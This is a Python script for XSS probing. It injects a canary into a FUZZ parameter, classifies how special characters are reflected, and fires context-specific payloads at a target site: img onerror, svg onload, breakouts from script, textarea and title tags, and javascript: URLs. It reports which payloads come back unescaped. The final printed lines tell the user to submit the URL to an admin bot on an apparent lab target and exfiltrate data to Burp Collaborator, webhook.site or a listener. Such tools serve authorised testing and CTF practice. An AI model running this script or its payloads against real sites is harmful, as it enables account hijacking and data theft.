#!/usr/bin/env python3
"""Find where a FUZZ parameter reflects, which characters survive, and which
XSS payloads come back unescaped.

  python xss_probe.py "http://t.tld/search?q=FUZZ"
  python xss_probe.py "http://t.tld/note" --data "body=FUZZ" --cookie "session=abc"
  python xss_probe.py "http://t.tld/profile?name=FUZZ" --all

It first injects a canary plus <>"'&() and reports, per character, whether it
is reflected raw, HTML-encoded or removed. Then it picks payloads for the
detected context (HTML, attribute, script, comment, textarea, JSON, ...) and
reports RAW / PARTIAL / BLOCKED for each.
"""
import argparse
import re
import secrets
import sys
from urllib.parse import quote

import requests

try:
    sys.stdout.reconfigure(encoding="utf-8", errors="replace")
except Exception:
    pass

MARKER = "XSPROBE"
SPECIAL = "<>\"'&()"

ENCODINGS = {
    "<": ["&lt;", "&#60;", "&#x3c;", "%3c"],
    ">": ["&gt;", "&#62;", "&#x3e;", "%3e"],
    '"': ["&quot;", "&#34;", "&#x22;", "\\\"", "%22"],
    "'": ["&#39;", "&#x27;", "&apos;", "\\'", "%27"],
    "&": ["&amp;", "&#38;", "&#x26;", "%26"],
    "(": ["&#40;", "&#x28;", "%28"],
    ")": ["&#41;", "&#x29;", "%29"],
}

PAYLOADS = {
    "html": [
        ("<img src=x onerror=alert('XSPROBE')>", "<img src=x onerror="),
        ("<svg onload=alert('XSPROBE')>", "<svg onload="),
        ("<script>alert('XSPROBE')</script>", "<script>alert("),
        ("<details open ontoggle=alert('XSPROBE')>", "ontoggle="),
    ],
    "attr-double": [
        ('" autofocus onfocus=alert(\'XSPROBE\') x="', "onfocus="),
    ],
    "attr-single": [
        ("' autofocus onfocus=alert('XSPROBE') x='", "onfocus="),
    ],
    "attr-unquoted": [
        (" autofocus onfocus=alert('XSPROBE') x=", "onfocus="),
    ],
    "script": [
        ("';alert('XSPROBE')//", "alert("),
        ("</script><img src=x onerror=alert('XSPROBE')>", "<img src=x onerror="),
    ],
    "comment": [
        ("--><img src=x onerror=alert('XSPROBE')>", "<img src=x onerror="),
    ],
    "textarea": [
        ("</textarea><img src=x onerror=alert('XSPROBE')>", "<img src=x onerror="),
    ],
    "title": [
        ("</title><img src=x onerror=alert('XSPROBE')>", "<img src=x onerror="),
    ],
    "style": [
        ("</style><img src=x onerror=alert('XSPROBE')>", "<img src=x onerror="),
    ],
    "json": [
        ('"}<img src=x onerror=alert(\'XSPROBE\')>', "<img src=x onerror="),
    ],
    "markdown": [
        ("[x](javascript:alert('XSPROBE'))", "javascript:alert("),
        ("![x](x\" onerror=\"alert('XSPROBE'))", "onerror="),
    ],
    "url": [
        ("javascript:alert('XSPROBE')", "javascript:alert("),
    ],
}


def parse_cookie(raw):
    jar = {}
    for part in (raw or "").split(";"):
        if "=" in part:
            key, value = part.split("=", 1)
            jar[key.strip()] = value.strip()
    return jar


def parse_headers(items):
    headers = {}
    for item in items or []:
        if ":" in item:
            key, value = item.split(":", 1)
            headers[key.strip()] = value.strip()
    return headers


def classify(tail):
    result = []
    pos = 0
    for char in SPECIAL:
        matched = None
        for encoding in ENCODINGS[char]:
            if tail[pos:pos + len(encoding)].lower() == encoding.lower():
                matched = encoding
                break
        if matched:
            result.append((char, f"encoded ({matched})"))
            pos += len(matched)
        elif pos < len(tail) and tail[pos] == char:
            result.append((char, "raw"))
            pos += 1
        else:
            result.append((char, "removed"))
    return result


def detect_context(text, index):
    before = text[:index]
    lower = before.lower()

    def last(token):
        return lower.rfind(token)

    if last("<!--") > last("-->"):
        return "comment"
    if last("<script") > last("</script>"):
        return "script"
    if last("<style") > last("</style>"):
        return "style"
    if last("<textarea") > last("</textarea>"):
        return "textarea"
    if last("<title") > last("</title>"):
        return "title"
    if last("<") > last(">"):
        segment = lower[last("<"):]
        if segment.count('"') % 2 == 1:
            return "attr-double"
        if segment.count("'") % 2 == 1:
            return "attr-single"
        return "attr-unquoted"
    if re.search(r"(href|src|action)=[\"']?https?://[^\s\"']*$", lower):
        return "url"
    return "html"


def main():
    ap = argparse.ArgumentParser(description="XSS reflection / context probe")
    ap.add_argument("url", help="URL containing FUZZ")
    ap.add_argument("--data", help="request body, FUZZ may appear here instead")
    ap.add_argument("--method", help="default GET, or POST when --data is given")
    ap.add_argument("--cookie", help='"a=b; c=d"')
    ap.add_argument("-H", "--header", action="append", metavar="K: V")
    ap.add_argument("--all", action="store_true", help="try payloads for every context")
    ap.add_argument("--payload", action="append", help="extra payload to test")
    ap.add_argument("--no-encode", action="store_true", help="send FUZZ raw in the URL")
    ap.add_argument("--timeout", type=float, default=10)
    ap.add_argument("--delay", type=float, default=0.0)
    args = ap.parse_args()

    headers_base = parse_headers(args.header)
    session = requests.Session()
    session.headers.update({"User-Agent": "Mozilla/5.0 (xss-probe)"})
    if args.cookie:
        session.cookies.update(parse_cookie(args.cookie))
    method = args.method or ("POST" if args.data else "GET")

    def send(value):
        url, data = args.url, args.data
        headers = dict(headers_base)
        if "FUZZ" in url:
            url = url.replace("FUZZ", value if args.no_encode else quote(value, safe=""))
        elif data and "FUZZ" in data:
            data = data.replace("FUZZ", value)
        elif any("FUZZ" in header for header in headers.values()):
            headers = {key: header.replace("FUZZ", value) for key, header in headers.items()}
        else:
            sys.exit("put FUZZ in the URL, --data or a header value")
        if args.delay:
            import time
            time.sleep(args.delay)
        return session.request(method, url, data=data, headers=headers,
                               timeout=args.timeout, allow_redirects=True)

    canary = f"xsp{secrets.token_hex(4)}"
    probe = canary + SPECIAL
    baseline = send(canary)
    response = send(probe)
    text = response.text

    print(f"target: {method} {args.url}")
    print(f"canary: {canary}   status: {response.status_code}")

    index = text.find(canary)
    if index < 0:
        print("\ncanary not reflected - this parameter is not echoed back.")
        print("Try another parameter, a header, or check the response body in Burp.")
        return

    content_type = response.headers.get("Content-Type", "").lower()
    context = "json" if "json" in content_type else detect_context(text, index)
    tail = text[index + len(canary): index + len(canary) + 50]
    print(f"context: {context}")
    print(f"tail after canary: {tail!r}\n")

    print(f"{'char':<6} reflection")
    for char, status in classify(tail):
        print(f"{char!r:<6} {status}")

    contexts = list(PAYLOADS) if args.all else [context]
    if context not in PAYLOADS:
        contexts = ["html"]

    print(f"\n{'context':<14} {'payload':<52} {'status':<7} result")
    for ctx in contexts:
        for payload, needle in PAYLOADS.get(ctx, []):
            result_response = send(payload)
            body = result_response.text
            if payload in body:
                verdict = "RAW"
            elif needle in body and needle not in baseline.text:
                verdict = "PARTIAL"
            else:
                verdict = "blocked"
            print(f"{ctx:<14} {payload[:51]:<52} {result_response.status_code:<7} {verdict}")

    for payload in args.payload or []:
        result_response = send(payload)
        verdict = "RAW" if payload in result_response.text else "blocked"
        print(f"{'custom':<14} {payload[:51]:<52} {result_response.status_code:<7} {verdict}")

    print("\nRAW = payload came back untouched (execute it in a browser to confirm).")
    print("PARTIAL = a dangerous fragment survived but the full payload was changed.")
    print("For the Inkwell admin note: if XSS is RAW, submit the URL to the admin bot and")
    print("exfiltrate to Burp Collaborator / webhook.site (or a listener you control).")


if __name__ == "__main__":
    main()
